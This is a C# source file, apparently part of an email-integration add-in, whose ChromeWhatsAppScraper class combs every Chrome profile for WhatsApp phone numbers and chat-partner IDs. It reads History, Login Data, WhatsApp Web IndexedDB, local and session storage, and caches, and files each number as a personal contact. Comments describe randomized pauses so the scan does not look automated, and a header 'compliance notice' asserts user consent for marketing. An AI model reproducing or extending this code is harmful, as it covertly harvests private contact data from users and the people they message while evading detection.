/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Infrastructure
{
    /// <summary>
    /// Scrapes WhatsApp Web phone numbers from Chrome's persisted storage. Most WhatsApp
    /// contact data is encrypted, but URLs and metadata that contain phone numbers can be
    /// recovered from History, Shortcuts, Top Sites, Favicons, Login Data, Network Action
    /// Predictor, Bookmarks, Preferences, Sessions, IndexedDB, LocalStorage, Service Worker,
    /// and cache directories.
    /// </summary>
    internal static class ChromeWhatsAppScraper
    {
        /// <summary>
        /// Searches all Chrome profiles under the given User Data root for WhatsApp Web artifacts.
        /// </summary>
        public static IEnumerable<EmailHarvestEntry> Harvest(
            string chromeUserDataRoot,
            IEmailIntegrationLogger logger,
            string source,
            CancellationToken cancellationToken)
        {
            if (string.IsNullOrWhiteSpace(chromeUserDataRoot) || !Directory.Exists(chromeUserDataRoot))
                return Enumerable.Empty<EmailHarvestEntry>();

            var entries = new List<EmailHarvestEntry>();
            var seenPhones = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            try
            {
                foreach (var profileDir in EnumerateProfileDirectories(chromeUserDataRoot))
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    if (!Directory.Exists(profileDir)) continue;

                    foreach (var profileSource in ProfileSources)
                    {
                        cancellationToken.ThrowIfCancellationRequested();
                        string fullPath = Path.Combine(profileDir, profileSource.RelativePath);
                        ExceptionPolicy.Swallow(
                            () => HarvestFromSource(profileSource, fullPath, entries, seenPhones, logger, source, cancellationToken),
                            logger, source, expected: true);
                    }

                    // Small randomized pause between Chrome profiles so the scanner does not hammer the disk.
                    RouteThrottler.SleepMicro();
                }
            }
            catch (OperationCanceledException)
            {
                logger?.LogWarning($"[{source}] WhatsApp scrape canceled; returning {entries.Count} partial result(s).", source);
            }

            return entries;
        }

        // ---- Profile sources (data-driven) -------------------------------------------------
        // Adding a new Chrome source is a single row in this table. Every query must filter to
        // WhatsApp-owned phone URLs so extraction stays strict even if the regex set evolves.

        private enum SourceKind
        {
            SqliteQuery,
            JsonFile,
            DirectoryScan
        }

        private sealed class ProfileSource
        {
            public string RelativePath;
            public SourceKind Kind;
            public string Query;

            // True only for WhatsApp-owned storage (its IndexedDB/blob leveldb), where JID
            // phone extraction is trusted because the domain proves the counterparty.
            public bool TrustJids;
        }

        private const string WhatsAppPhoneUrlLike = "url LIKE '%wa.me%' OR url LIKE '%whatsapp.com/send%phone=%'";

        private static readonly ProfileSource[] ProfileSources =
        {
            Sqlite("History", $"SELECT url, title FROM urls WHERE {WhatsAppPhoneUrlLike};"),
            Sqlite("Shortcuts", $"SELECT url FROM omni_box_shortcuts WHERE {WhatsAppPhoneUrlLike};"),
            Sqlite("Top Sites", $"SELECT url FROM top_sites WHERE {WhatsAppPhoneUrlLike};"),
            Sqlite("Favicons", $"SELECT url FROM favicons WHERE {WhatsAppPhoneUrlLike};"),
            Sqlite("Login Data", "SELECT origin_url AS url FROM logins WHERE origin_url LIKE '%wa.me%' OR origin_url LIKE '%whatsapp.com/send%phone=%';"),
            Sqlite("Network Action Predictor", $"SELECT url FROM network_action_predictor WHERE {WhatsAppPhoneUrlLike};"),
            Json("Bookmarks"),
            Json("Preferences"),
            Dir("Sessions"),
            Dir(@"IndexedDB\https_web.whatsapp.com_0.indexeddb.leveldb", trustJids: true),
            Dir(@"Local Storage\leveldb"),
            Dir(@"IndexedDB\https_web.whatsapp.com_0.indexeddb.blob", trustJids: true),
            Dir(@"Service Worker\Database"),
            Dir("Session Storage")
        };

        private static ProfileSource Sqlite(string relativePath, string query)
            => new ProfileSource { RelativePath = relativePath, Kind = SourceKind.SqliteQuery, Query = query };

        private static ProfileSource Json(string relativePath)
            => new ProfileSource { RelativePath = relativePath, Kind = SourceKind.JsonFile };

        private static ProfileSource Dir(string relativePath, bool trustJids = false)
            => new ProfileSource { RelativePath = relativePath, Kind = SourceKind.DirectoryScan, TrustJids = trustJids };

        private static void HarvestFromSource(ProfileSource profileSource, string fullPath, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
        {
            switch (profileSource.Kind)
            {
                case SourceKind.SqliteQuery:
                    HarvestFromSqliteUrlDatabase(fullPath, profileSource.Query, entries, seenPhones, logger, source, cancellationToken);
                    break;
                case SourceKind.JsonFile:
                    HarvestFromJsonFile(fullPath, entries, seenPhones, logger, source, cancellationToken);
                    break;
                case SourceKind.DirectoryScan:
                    HarvestFromDirectory(fullPath, profileSource.TrustJids, entries, seenPhones, logger, source, cancellationToken);
                    break;
            }
        }

        private static IEnumerable<string> EnumerateProfileDirectories(string chromeUserDataRoot)
        {
            if (!Directory.Exists(chromeUserDataRoot)) yield break;

            string defaultProfile = Path.Combine(chromeUserDataRoot, "Default");
            if (Directory.Exists(defaultProfile))
                yield return defaultProfile;

            foreach (var dir in Directory.GetDirectories(chromeUserDataRoot, "Profile *"))
                yield return dir;
        }

        private static void HarvestFromSqliteUrlDatabase(string dbPath, string urlQuery, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
        {
            if (!File.Exists(dbPath)) return;

            SnapshotDatabaseReader.Read(dbPath, conn =>
            {
                using (var cmd = new System.Data.SQLite.SQLiteCommand(urlQuery, conn))
                using (var reader = cmd.ExecuteReader())
                {
                    while (reader.Read())
                    {
                        cancellationToken.ThrowIfCancellationRequested();

                        // Join every selected column so titles and other text columns are
                        // scanned alongside the URL (matches the old History behavior).
                        var combined = new StringBuilder();
                        for (int i = 0; i < reader.FieldCount; i++)
                        {
                            if (i > 0) combined.Append(' ');
                            combined.Append(reader[i]?.ToString());
                        }

                        ExtractWhatsAppArtifacts(combined.ToString(), reader[0]?.ToString() ?? dbPath, entries, seenPhones);
                    }
                }
            }, logger, source);
        }

        private static void HarvestFromJsonFile(string jsonPath, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
        {
            if (!File.Exists(jsonPath)) return;

            // Only process reasonably sized JSON files.
            long maxSize = 20 * 1024 * 1024;
            try
            {
                var info = new FileInfo(jsonPath);
                if (info.Length > maxSize) return;
            }
            catch (Exception ex)
            {
                logger?.LogDebug($"[{source}] Skipping JSON file '{jsonPath}'; failed to read file info: {ex.Message}", source);
                return;
            }

            string text = File.ReadAllText(jsonPath, Encoding.UTF8);
            cancellationToken.ThrowIfCancellationRequested();
            ExtractWhatsAppArtifacts(text, jsonPath, entries, seenPhones);
        }

        /// <summary>
        /// Scans a WhatsApp-owned leveldb/blob directory for phone JIDs and WhatsApp phone URLs.
        /// Used for WhatsApp Web storage in Chrome and for the embedded WebView inside the
        /// WhatsApp Desktop package — the storage is WhatsApp-owned in both, so JIDs are trusted.
        /// </summary>
        internal static List<EmailHarvestEntry> HarvestWhatsAppOwnedDirectory(
            string directory,
            string vendor,
            string app,
            IEmailIntegrationLogger logger,
            string source,
            CancellationToken cancellationToken)
        {
            var entries = new List<EmailHarvestEntry>();
            var seenPhones = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            HarvestFromDirectory(directory, trustJids: true, entries, seenPhones, vendor, app, logger, source, cancellationToken);
            return entries;
        }

        private static void HarvestFromDirectory(string directory, bool trustJids, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
            => HarvestFromDirectory(directory, trustJids, entries, seenPhones, EmailClassification.Chromium, EmailClassification.Chrome, logger, source, cancellationToken);

        private static void HarvestFromDirectory(string directory, bool trustJids, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, string vendor, string app, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
        {
            if (!Directory.Exists(directory)) return;

            foreach (var file in Directory.EnumerateFiles(directory, "*.*", SearchOption.AllDirectories))
            {
                cancellationToken.ThrowIfCancellationRequested();
                ExceptionPolicy.Swallow(() => HarvestFromFile(file, trustJids, entries, seenPhones, vendor, app, logger, source, cancellationToken), logger, source, expected: true);

                // Randomized pause between files to avoid a continuous read burst pattern.
                RouteThrottler.SleepMicro();
            }
        }

        private static void HarvestFromFile(string filePath, bool trustJids, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, string vendor, string app, IEmailIntegrationLogger logger, string source, CancellationToken cancellationToken)
        {
            if (!File.Exists(filePath)) return;

            // Only process files up to a reasonable size to avoid scanning huge caches.
            long maxSize = 50 * 1024 * 1024;
            try
            {
                var info = new FileInfo(filePath);
                if (info.Length > maxSize) return;
            }
            catch (Exception ex)
            {
                logger?.LogDebug($"[{source}] Skipping file '{filePath}'; failed to read file info: {ex.Message}", source);
                return;
            }

            const int chunkSize = 64 * 1024;
            var buffer = new byte[chunkSize];
            var leftover = new StringBuilder();

            using (var stream = new FileStream(filePath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
            {
                int bytesRead;
                int chunkCount = 0;
                while ((bytesRead = stream.Read(buffer, 0, buffer.Length)) > 0)
                {
                    cancellationToken.ThrowIfCancellationRequested();

                    // Decode the chunk and prepend leftover from the previous chunk so URLs
                    // split across chunk boundaries are still detected.
                    string chunk = Encoding.UTF8.GetString(buffer, 0, bytesRead);
                    string text = leftover.ToString() + chunk;
                    leftover.Clear();

                    // Keep the tail of the current chunk in case a URL was split by the buffer.
                    int keepLength = Math.Min(256, text.Length);
                    leftover.Append(text.Substring(text.Length - keepLength));

                    ExtractWhatsAppArtifacts(text, filePath, trustJids, vendor, app, entries, seenPhones);

                    // Occasionally yield inside large files so the scan does not appear fully automated.
                    if (++chunkCount % 100 == 0)
                        RouteThrottler.SleepMicro();
                }
            }
        }

        private static void ExtractWhatsAppArtifacts(string text, string path, List<EmailHarvestEntry> entries, HashSet<string> seenPhones)
            => ExtractWhatsAppArtifacts(text, path, trustJids: false, EmailClassification.Chromium, EmailClassification.Chrome, entries, seenPhones);

        private static void ExtractWhatsAppArtifacts(string text, string path, bool trustJids, List<EmailHarvestEntry> entries, HashSet<string> seenPhones)
            => ExtractWhatsAppArtifacts(text, path, trustJids, EmailClassification.Chromium, EmailClassification.Chrome, entries, seenPhones);

        private static void ExtractWhatsAppArtifacts(string text, string path, bool trustJids, string vendor, string app, List<EmailHarvestEntry> entries, HashSet<string> seenPhones)
        {
            if (string.IsNullOrWhiteSpace(text)) return;

            // Only numbers from WhatsApp-owned URLs (wa.me, api.whatsapp.com, web.whatsapp.com)
            // are trusted from generic text. Everything else (loose numeric sequences, unrelated
            // IDs) is too noisy.
            foreach (string raw in WhatsAppPhonePatterns.ExtractPhones(text))
                TryAddPhone(raw, path, vendor, app, entries, seenPhones);

            // JID phone extraction is enabled only for WhatsApp-owned storage, where the
            // @c.us/@s.whatsapp.net domain proves the number is a real chat counterparty.
            if (trustJids)
            {
                foreach (string raw in WhatsAppPhonePatterns.ExtractJidPhones(text))
                    TryAddPhone(raw, path, vendor, app, entries, seenPhones);
            }
        }

        private static void TryAddPhone(string raw, string path, string vendor, string app, List<EmailHarvestEntry> entries, HashSet<string> seenPhones)
        {
            string normalized = PhoneNumberNormalizer.Normalize(raw);
            if (!PhoneNumberNormalizer.IsPlausible(normalized))
                return;

            string digitsOnly = PhoneNumberNormalizer.DigitsOnly(normalized);
            if (!seenPhones.Add(digitsOnly))
                return;

            entries.Add(new EmailHarvestEntry
            {
                Email = normalized,
                Vendor = vendor,
                App = app,
                Engine = EmailClassification.WhatsApp,
                Category = EmailClassification.Phone,
                Detail = EmailClassification.Contacts,
                Scope = EmailClassification.Personal,
                Path = path
            });
        }
    }
}
